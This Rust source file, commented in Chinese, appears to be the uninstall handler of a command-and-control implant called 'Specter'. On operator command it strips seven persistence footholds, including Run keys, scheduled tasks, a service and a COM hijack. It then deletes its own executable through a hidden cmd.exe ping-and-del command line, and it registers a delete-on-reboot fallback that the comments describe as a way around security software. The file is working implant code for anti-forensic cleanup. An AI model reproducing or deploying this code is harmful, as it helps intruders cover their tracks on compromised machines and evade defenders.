//! `CommandUninstall`（3010）处理器：清理持久化 → 删除自身 → 退出。
//!
//! 为什么需要一条独立的卸载命令：Specter 的持久化有七个互不重叠的落地点
//! （注册表 Run 键、启动目录脚本、PowerShell profile 标记块、两个计划任务、
//! Windows 服务、COM 劫持），操作员清理时必须一次全覆盖，漏掉任何一条都会在
//! 下次登录或下次触发 COM 对象时复活。本模块按「全部尝试、逐项报告」执行：
//! 单项失败不阻断后续，最终汇总成一段中文输出回给操作员。
//!
//! 载荷格式（全部小端）：

#![allow(dead_code)]

//! `[flags: u32][delay_seconds: u32][spec_len: u32][PSP1 TLV spec]`
//! - `flags` 位定义见 [`FLAG_REMOVE_PERSISTENCE`] / [`FLAG_DELETE_SELF`] /
//!   [`FLAG_EXIT_AFTER`]；载荷不足 4 字节时使用默认值 [`DEFAULT_UNINSTALL_FLAGS`]。
//! - `delay_seconds` 是删除自身文件前的等待秒数；超过
//!   [`MAX_DELETE_DELAY_SECONDS`] 会被钳制，载荷不足 8 字节时使用
//!   [`DEFAULT_DELETE_DELAY_SECONDS`]。
//! - `spec` 是 master 下发的名称集合（版本 1 TLV），必填；缺失或版本错误时
//!   直接返回错误，绝不回退默认名称去清理错误的目标。
//!
//! 自删除原理：Windows 允许重命名正在运行的 exe，但不允许直接删除。
//! 因此这里派生一个无窗口的一次性 `cmd.exe`，等本进程退出后再执行
//! `del /f /q`；同时用 `MoveFileExW(MOVEFILE_DELAY_UNTIL_REBOOT)` 登记
//! 重启删除作为兜底，覆盖「cmd 被安全软件拦截」的情况。

use std::path::Path;

use red_cell_common::demon::PhantomPersistOp;
use tracing::{info, warn};

use super::persist::{
    PersistNames, ScheduledTaskScope, SpecterPersistMethod, install_persist_names,
    parse_persist_names, persist_com_hijack, persist_powershell_profile, persist_registry_run_key,
    persist_scheduled_task, persist_service, persist_startup_folder,
};
use super::{PluginResult, parse_bytes_le, parse_u32_le};

/// 3010 固定头长度：`[flags u32][delay_seconds u32]`。
const UNINSTALL_HEADER_BYTES: usize = 8;

/// 位 0：清理七种持久化落地点。
pub(super) const FLAG_REMOVE_PERSISTENCE: u32 = 1 << 0;

/// 位 1：删除当前正在运行的 exe。
pub(super) const FLAG_DELETE_SELF: u32 = 1 << 1;

/// 位 2：把汇总结果回包给 teamserver 后再退出进程。
pub(super) const FLAG_EXIT_AFTER: u32 = 1 << 2;

/// 默认动作掩码：清持久化 + 删自身 + 回包后退出。
///
/// 装卸载是操作员的常见语义，默认全做可以避免「只删了 exe，
/// 下次登录又被 Run 键拉起来」这种半吊子状态。
pub(super) const DEFAULT_UNINSTALL_FLAGS: u32 =
    FLAG_REMOVE_PERSISTENCE | FLAG_DELETE_SELF | FLAG_EXIT_AFTER;

/// 默认自删除延迟，单位：秒。
///
/// 取 3 秒：足够让回包经过 TCP/TLS 发送并落库，又不至于让操作员等太久。
pub(super) const DEFAULT_DELETE_DELAY_SECONDS: u32 = 3;

/// 自删除延迟上限，单位：秒。
///
/// 上限存在的意义是防止异常载荷让文件在几分钟后才消失，导致操作员误判
/// 卸载失败；60 秒足够覆盖慢速链路上的回包与日志刷盘。
pub(super) const MAX_DELETE_DELAY_SECONDS: u32 = 60;

/// 解析后的卸载参数。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) struct UninstallOptions {
    /// 动作位掩码；每一位的含义见本模块顶部常量。
    pub(super) flags: u32,
    /// 删除自身前的等待秒数，已钳制到上限。
    pub(super) delay_seconds: u32,
}

/// 解析卸载载荷；任何截断都回退到默认值，绝不因为缺字段而拒绝执行。
///
/// 设计取舍：卸载是「尽力清理」动作，载荷缺字段更可能是老版本前端或
/// 手工调试，而不是攻击；回退默认值比返回解析错误更符合操作员预期。
pub(super) fn parse_uninstall_options(payload: &[u8]) -> UninstallOptions {
    let mut offset = 0;

    let flags = match parse_u32_le(payload, &mut offset) {
        Ok(value) => value,
        Err(_) => {
            return UninstallOptions {
                flags: DEFAULT_UNINSTALL_FLAGS,
                delay_seconds: DEFAULT_DELETE_DELAY_SECONDS,
            };
        }
    };

    let delay_seconds = match parse_u32_le(payload, &mut offset) {
        Ok(value) => value.min(MAX_DELETE_DELAY_SECONDS),
        Err(_) => DEFAULT_DELETE_DELAY_SECONDS,
    };

    UninstallOptions { flags, delay_seconds }
}

/// 解析 3010 载荷尾部名称 spec：`[len u32 LE][PSP1 TLV]`。
///
/// 没有尾部 spec 时返回 `Ok(None)`；调用方按 A4 契约拒绝执行，而不是回退默认名称。
pub(super) fn parse_uninstall_names(payload: &[u8]) -> Result<Option<PersistNames>, &'static str> {
    let mut offset = UNINSTALL_HEADER_BYTES;
    let Ok(blob) = parse_bytes_le(payload, &mut offset) else {
        return Ok(None);
    };
    parse_persist_names(&blob)
        .map(Some)
        .ok_or("invalid persistence name spec in CommandUninstall payload")
}

/// 处理 `CommandUninstall`（3010）。
///
/// 执行顺序固定为「清持久化 → 删自身 → 退出」：
/// 先清持久化，即使自删除失败，至少不会在下次登录时复活；
/// 退出放在最后，保证汇总结果已经进入回包。
pub(super) fn handle_uninstall(payload: &[u8]) -> PluginResult {
    let options = parse_uninstall_options(payload);
    // 卸载与安装必须使用同一套名称；没有 spec 的旧载荷回退默认名称。
    let names = match parse_uninstall_names(payload) {
        Ok(Some(names)) => names,
        Ok(None) => {
            return super::error_output_response(
                "CommandUninstall missing persistence name spec (expected from master)",
            );
        }
        Err(message) => return super::error_output_response(message),
    };
    let _names_guard = install_persist_names(names);
    info!(
        flags = options.flags,
        delay_seconds = options.delay_seconds,
        "CommandUninstall: starting"
    );

    let mut lines: Vec<String> = Vec::new();
    let mut failures: Vec<String> = Vec::new();

    if options.flags & FLAG_REMOVE_PERSISTENCE != 0 {
        remove_all_persistence(&mut lines, &mut failures);
    } else {
        lines.push("持久化清理：已跳过（flags 未置位）".to_string());
    }

    if options.flags & FLAG_DELETE_SELF != 0 {
        schedule_self_delete_step(options.delay_seconds, &mut lines, &mut failures);
    } else {
        lines.push("自删除：已跳过（flags 未置位）".to_string());
    }

    // 有任何失败就保持进程存活：操作员可以修正环境后重发，而不是丢失会话。
    let exit_after = options.flags & FLAG_EXIT_AFTER != 0 && failures.is_empty();
    if options.flags & FLAG_EXIT_AFTER != 0 {
        lines.push(if exit_after {
            "退出：回包后退出进程".to_string()
        } else {
            "退出：已取消（存在失败项，Agent 保持运行以便重试）".to_string()
        });
    }

    let mut text = lines.join("\n");
    if !failures.is_empty() {
        text.push_str("\n\n失败项：\n");
        text.push_str(&failures.join("\n"));
    }

    let result = if failures.is_empty() {
        super::text_output_response(&text)
    } else {
        super::error_output_response(&format!("卸载未完全成功：\n{text}"))
    };

    match (exit_after, result) {
        (true, PluginResult::Output(text)) => {
            info!("CommandUninstall: operations complete — replying then exiting");
            PluginResult::OutputThenExit(text)
        }
        (_, other) => other,
    }
}

/// 依次移除七种持久化，单项失败只记录、不中断后续。
fn remove_all_persistence(lines: &mut Vec<String>, failures: &mut Vec<String>) {
    // 用固定顺序遍历，保证输出在不同运行之间可比较。
    let mechanisms = [
        SpecterPersistMethod::RegistryRunKey,
        SpecterPersistMethod::StartupFolder,
        SpecterPersistMethod::PowerShellProfile,
        SpecterPersistMethod::ScheduledTaskUser,
        SpecterPersistMethod::ScheduledTaskSystem,
        SpecterPersistMethod::Service,
        SpecterPersistMethod::ComHijack,
    ];

    for method in mechanisms {
        let label = persist_method_label(method);
        let result = match method {
            SpecterPersistMethod::RegistryRunKey => {
                persist_registry_run_key(PhantomPersistOp::Remove, "")
            }
            SpecterPersistMethod::StartupFolder => {
                persist_startup_folder(PhantomPersistOp::Remove, "")
            }
            SpecterPersistMethod::PowerShellProfile => {
                persist_powershell_profile(PhantomPersistOp::Remove, "")
            }
            // 两个计划任务分别对应当前用户和 SYSTEM，删除时按各自的账户域执行，
            // 否则普通权限删除 SYSTEM 任务会因权限不足直接失败。
            SpecterPersistMethod::ScheduledTaskUser => persist_scheduled_task(
                PhantomPersistOp::Remove,
                "",
                ScheduledTaskScope::CurrentUser,
            ),
            SpecterPersistMethod::ScheduledTaskSystem => {
                persist_scheduled_task(PhantomPersistOp::Remove, "", ScheduledTaskScope::System)
            }
            SpecterPersistMethod::Service => persist_service(PhantomPersistOp::Remove, ""),
            SpecterPersistMethod::ComHijack => {
                persist_com_hijack(PhantomPersistOp::Remove, "", &[])
            }
        };

        match result {
            Ok(message) => {
                info!(mechanism = label, detail = %message, "uninstall: persistence removed");
                lines.push(format!("{label}：{message}"));
            }
            Err(message) => {
                warn!(mechanism = label, detail = %message, "uninstall: persistence removal failed");
                lines.push(format!("{label}：失败"));
                failures.push(format!("{label}：{message}"));
            }
        }
    }
}

/// 持久化方式的中文名；同时用于日志字段与回包文案。
fn persist_method_label(method: SpecterPersistMethod) -> &'static str {
    match method {
        SpecterPersistMethod::RegistryRunKey => "注册表 Run 键",
        SpecterPersistMethod::StartupFolder => "启动目录脚本",
        SpecterPersistMethod::PowerShellProfile => "PowerShell profile",
        SpecterPersistMethod::ScheduledTaskUser => "计划任务（当前用户登录）",
        SpecterPersistMethod::ScheduledTaskSystem => "计划任务（SYSTEM 开机）",
        SpecterPersistMethod::Service => "Windows 服务",
        SpecterPersistMethod::ComHijack => "COM 劫持",
    }
}

/// 解析当前 exe 路径并安排自删除，把结果写进汇总。
fn schedule_self_delete_step(
    delay_seconds: u32,
    lines: &mut Vec<String>,
    failures: &mut Vec<String>,
) {
    let exe = match std::env::current_exe() {
        Ok(path) => path,
        Err(error) => {
            let message = format!("无法获取当前 exe 路径：{error}");
            warn!(%message, "uninstall: current_exe failed");
            lines.push("自删除：失败".to_string());
            failures.push(message);
            return;
        }
    };

    match schedule_self_delete(&exe, delay_seconds) {
        Ok(()) => {
            info!(path = %exe.display(), delay_seconds, "uninstall: self-delete scheduled");
            lines.push(format!("自删除：已安排 {delay_seconds} 秒后删除 {}", exe.display()));
        }
        Err(message) => {
            warn!(path = %exe.display(), %message, "uninstall: self-delete scheduling failed");
            lines.push("自删除：失败".to_string());
            failures.push(format!("自删除失败：{message}"));
        }
    }
}

/// 构造自删除命令行（纯函数，便于单测）。
///
/// 用 `ping -n <delay+1>` 而不是 `timeout`：`timeout` 需要可用的控制台输入句柄，
/// 在无窗口、无交互的注入进程里会直接报错；`ping` 在所有 Windows 会话里都可用。
/// `-n` 的语义是「发送次数」，第 1 次立即返回，之后每次约 1 秒，所以等待
/// `delay` 秒要传 `delay + 1`。
pub(super) fn build_self_delete_command(exe: &Path, delay_seconds: u32) -> String {
    let ping_count = delay_seconds.saturating_add(1);
    format!("ping -n {ping_count} 127.0.0.1 >nul & del /f /q \"{}\"", exe.display())
}

/// 测试环境：只记录调度意图，绝不真的启动 cmd 或删除测试可执行文件。
#[cfg(test)]
fn schedule_self_delete(exe: &Path, delay_seconds: u32) -> Result<(), String> {
    use std::path::PathBuf;
    use std::sync::{Mutex, OnceLock};

    static LOG: OnceLock<Mutex<Vec<(PathBuf, u32)>>> = OnceLock::new();
    let mut entries = LOG
        .get_or_init(|| Mutex::new(Vec::new()))
        .lock()
        .map_err(|_| "测试自删除日志锁已中毒".to_string())?;
    entries.push((exe.to_path_buf(), delay_seconds));
    Ok(())
}

/// Windows 生产实现：派生一次性的无窗口 cmd，并登记重启删除兜底。
#[cfg(all(windows, not(test)))]
fn schedule_self_delete(exe: &Path, delay_seconds: u32) -> Result<(), String> {
    use std::os::windows::process::CommandExt;
    use std::process::{Command, Stdio};

    /// `CREATE_NO_WINDOW`：不创建控制台窗口，避免在交互式桌面上闪黑框。
    /// 取值来自 Win32 `CreateProcess` 文档（0x08000000）。
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;

    let command_line = build_self_delete_command(exe, delay_seconds);
    // 必须用 raw_arg：`Command::arg` 会按 CreateProcess 规则重新加引号，
    // 把内层 `"C:\...\specter.exe"` 转义成 `\"...\"`；cmd.exe 不认反斜杠转义，
    // 实测会导致 del 找不到目标文件（进程退出后 exe 仍然保留）。
    // raw_arg 把整段命令行原样交给 cmd.exe，行为与手工在 cmd 里执行一致。
    let spawn_result = Command::new("cmd.exe")
        .raw_arg(format!("/C {command_line}"))
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .creation_flags(CREATE_NO_WINDOW)
        .spawn();

    if let Err(error) = spawn_result {
        return Err(format!("启动自删除 cmd 失败：{error}"));
    }

    // 兜底：即使 cmd 被安全软件拦截，重启后也由系统删除该文件。
    // 失败不视为整体失败——主路径已经调度成功。
    if let Err(message) = schedule_delete_on_reboot(exe) {
        warn!(path = %exe.display(), %message, "uninstall: reboot-delete fallback failed");
    }

    Ok(())
}

/// 非 Windows 构建的占位实现；Specter 的发布目标只有 Windows。
#[cfg(all(not(windows), not(test)))]
fn schedule_self_delete(_exe: &Path, _delay_seconds: u32) -> Result<(), String> {
    Err("自删除仅支持 Windows".to_string())
}

/// 调用 `MoveFileExW(path, NULL, MOVEFILE_DELAY_UNTIL_REBOOT)` 登记重启删除。
#[cfg(all(windows, not(test)))]
#[allow(unsafe_code)]
fn schedule_delete_on_reboot(exe: &Path) -> Result<(), String> {
    use std::os::windows::ffi::OsStrExt;
    use windows_sys::Win32::Storage::FileSystem::{MOVEFILE_DELAY_UNTIL_REBOOT, MoveFileExW};

    // MoveFileExW 需要以 NUL 结尾的 UTF-16 路径；current_exe 的返回值为合法路径，
    // 这里只做编码，不改变语义。
    let wide: Vec<u16> = exe.as_os_str().encode_wide().chain(std::iter::once(0)).collect();

    // SAFETY:
    // - `wide` 是拥有所有权的、以 NUL 结尾的 UTF-16 缓冲区，在调用期间不会被移动或释放；
    // - 第二个参数为 NULL 表示「删除」，符合 API 对 MOVEFILE_DELAY_UNTIL_REBOOT 的要求；
    // - 返回值仅用于判断成功与否，不保留任何裸指针。
    let ok = unsafe { MoveFileExW(wide.as_ptr(), std::ptr::null(), MOVEFILE_DELAY_UNTIL_REBOOT) };
    if ok == 0 {
        return Err(format!("MoveFileExW 失败，GetLastError={}", std::io::Error::last_os_error()));
    }
    Ok(())
}
